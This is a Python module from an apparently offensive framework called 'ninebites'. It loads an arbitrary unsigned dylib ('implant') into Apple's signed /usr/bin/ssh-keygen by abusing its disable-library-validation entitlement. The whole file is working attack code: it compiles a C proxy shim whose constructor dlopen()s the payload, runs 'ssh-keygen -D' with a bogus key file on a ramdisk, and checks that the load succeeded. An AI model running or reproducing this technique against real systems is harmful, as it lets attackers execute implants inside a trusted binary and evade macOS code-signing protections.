#!/usr/bin/env python3
"""Load a dylib into ssh-keygen.

/usr/bin/ssh-keygen carries `com.apple.security.cs.disable-library-validation`
to true, so `ssh-keygen -D <dylib>` dlopen()s an arbitrary unsigned dylib.
ssh-keygen only fully loads a provider that exports C_GetFunctionList, so
this module builds a tiny proxy with clang. The proxy exports
C_GetFunctionList and its constructor dlopen()s the dylib given in the
`dylib` parameter. The payload therefore does not need any PKCS#11 exports. Its
constructors run inside the ssh-keygen process. ssh-keygen is run with a
nonexistent key file, so after the load the host aborts before doing any
real work (no key is generated or read). The payload may call exit() in
its constructor to stop the host immediately after the load.

Run directly:
    python3 modules/post/migrate/ssh_keygen.py /tmp/implant.dylib

Run via framework:
    python3 9bites_framework.py run post/migrate/ssh_keygen \
        dylib=/tmp/implant.dylib

Call from a module:
    from ninebites import run_module
    run_module("post/migrate/ssh_keygen", dylib="/tmp/implant.dylib")
"""

import os
import stat
import subprocess
import sys
import tempfile

sys.path.insert(
    0,
    os.path.join(os.path.dirname(os.path.abspath(__file__)),
                 "..", "..", "..", "lib"),
)
sys.dont_write_bytecode = True

from ninebites import ramdisk
from ninebites import (
    CLANG,
    SSH_KEYGEN,
    log_info,
    log_success,
    log_warning,
    module_output,
)

NAME = "ssh_keygen"
DESCRIPTION = "Load `dylib` into /usr/bin/ssh-keygen via `ssh-keygen -D`."
AUTHOR = "Frederick Kaludis (@Coiffeur0x90)"

TIMEOUT = 60
ENV_VAR = "NINEBITES_PROXY_DYLIB"
MACHO_MAGICS = (
    b"\xca\xfe\xba\xbe", b"\xca\xfe\xba\xbf",  # fat
    b"\xfe\xed\xfa\xce", b"\xfe\xed\xfa\xcf",  # 32-bit
    b"\xce\xfa\xed\xfe", b"\xcf\xfa\xed\xfe",  # 64-bit
)
# ssh-keygen diagnostics proving the provider image was opened.
LOADED_MARKERS = ("C_GetFunctionList", "not a PKCS11 library")

# Generic proxy: passes ssh-keygen's C_GetFunctionList presence check, then
# loads the real payload from the environment at dlopen time.
SHIM_SOURCE = """#include <dlfcn.h>
#include <stdlib.h>

void *C_GetFunctionList(void) { return (void *)0; }

__attribute__((constructor)) static void ninebites_proxy(void) {
    const char *payload = getenv("NINEBITES_PROXY_DYLIB");
    if (payload != NULL && payload[0] != '\\0') {
        dlopen(payload, RTLD_NOW | RTLD_GLOBAL);
    }
}
"""


def _check_dylib(dylib):
    raw = str(dylib).strip()
    if len(raw) >= 2 and raw[0] == raw[-1] and raw[0] in "\"'":
        raw = raw[1:-1]  # defensive: strip leftover matching quotes
    if not raw:
        raise ValueError("dylib is required, e.g. dylib=/tmp/implant.dylib")
    try:
        path = os.path.realpath(raw)
    except (TypeError, ValueError, OSError) as e:
        raise ValueError(f"invalid dylib path {raw!r}: {e}")
    try:
        info = os.lstat(path)
    except OSError:
        raise ValueError(f"dylib not found: {raw}")
    if not stat.S_ISREG(info.st_mode):
        raise ValueError(f"dylib is not a regular file: {path}")
    try:
        with open(path, "rb") as handle:
            head = handle.read(4)
    except OSError as e:
        raise ValueError(f"dylib is not readable: {e}")
    if head not in MACHO_MAGICS:
        raise ValueError(f"dylib is not a Mach-O image: {path}")
    return path


def _build_shim(directory):
    """Compile the generic C_GetFunctionList proxy shim."""
    source = os.path.join(directory, "ninebites_proxy.c")
    shim = os.path.join(directory, "ninebites_proxy.dylib")
    with open(source, "w", encoding="utf-8") as handle:
        handle.write(SHIM_SOURCE)
    proc = subprocess.run(
        [CLANG, "-dynamiclib", "-o", shim, source],
        capture_output=True,
        text=True,
        timeout=TIMEOUT,
        check=False,
    )
    if proc.returncode != 0 or not os.path.isfile(shim):
        raise RuntimeError(
            f"could not build the proxy shim: "
            f"{(proc.stderr or proc.stdout).strip() or proc.returncode}"
        )
    return shim


@module_output(NAME)
def run(dylib=""):
    try:
        path = _check_dylib(dylib)
    except ValueError as e:
        log_warning(f"ssh-keygen dylib: {e}")
        return {"ok": False, "error": str(e)}

    for tool, label in ((SSH_KEYGEN, "ssh-keygen"), (CLANG, "clang")):
        if not os.path.isfile(tool) or not os.access(tool, os.X_OK):
            error = f"{label} is not available at {tool}"
            log_warning(f"ssh-keygen dylib: {error}")
            return {"ok": False, "error": error}

    log_info(f"ssh-keygen dylib: proxy-loading {path} via -D provider")
    try:
        mountpoint, _created = ramdisk.ensure_ramdisk()
        with tempfile.TemporaryDirectory(
            prefix="9bites-keygen-", dir=mountpoint
        ) as tmp:
            shim = _build_shim(tmp)
            # Nonexistent key file: ssh-keygen dlopen()s the -D provider
            # first, then aborts on the missing key before doing real work.
            bogus_key = os.path.join(tmp, "no-such-key")
            env = dict(os.environ)
            env[ENV_VAR] = path
            # paths passed as argv/env, not through a shell -> no quoting
            proc = subprocess.run(
                [SSH_KEYGEN, "-D", shim, "-l", "-f", bogus_key],
                capture_output=True,
                text=True,
                timeout=TIMEOUT,
                check=False,
                env=env,
            )
    except (OSError, RuntimeError, subprocess.TimeoutExpired) as e:
        log_warning(f"ssh-keygen dylib: {e}")
        return {"ok": False, "dylib": path, "error": str(e)}

    output = (proc.stderr or "") + (proc.stdout or "")
    # The shim passes the C_GetFunctionList check and dlopen()s the payload,
    # so the payload's constructors run at load time. If the payload calls
    # exit(N) in its constructor the host exits with N (clean load-and-
    # exit); a signal exit means the host died after the load. rc 255/1
    # without diagnostics is the host's own error path with no load.
    loaded = (
        proc.returncode == 0
        or proc.returncode < 0
        or proc.returncode not in (1, 255)
        or any(marker in output for marker in LOADED_MARKERS)
    )
    result = {
        "ok": loaded,
        "dylib": path,
        "shim": shim,
        "target": SSH_KEYGEN,
        "ramdisk": mountpoint,
        "dylib_loaded": loaded,
        "returncode": proc.returncode,
        "output": proc.stdout,
        "stderr": proc.stderr,
    }
    if loaded:
        if 0 < proc.returncode < 255 and proc.returncode != 1:
            log_success(
                f"ssh-keygen dylib: {path} loaded by {SSH_KEYGEN} via {shim}. "
                f"Payload constructor exited the host with code "
                f"{proc.returncode}"
            )
            result["note"] = (
                "payload constructor called exit(). Host stopped right "
                "after the payload was loaded"
            )
        elif proc.returncode < 0:
            log_success(
                f"ssh-keygen dylib: {path} was loaded by {SSH_KEYGEN} via "
                f"{shim}. Host died with signal {-proc.returncode} after "
                "the load"
            )
            result["note"] = (
                "target terminated by signal after the payload load; "
                "payload constructors executed"
            )
        elif proc.returncode == 0:
            log_success(
                f"ssh-keygen dylib: {path} loaded by {SSH_KEYGEN} via {shim}"
            )
        else:
            log_success(
                f"ssh-keygen dylib: {path} was loaded by {SSH_KEYGEN} via "
                f"{shim}"
            )
    else:
        log_warning(
            f"ssh-keygen dylib: {SSH_KEYGEN} did not load {path}: "
            f"{output.strip()}"
        )
        result["error"] = output.strip() or f"exit status {proc.returncode}"
    return result


if __name__ == "__main__":
    run(dylib=sys.argv[1] if len(sys.argv) > 1 else "")
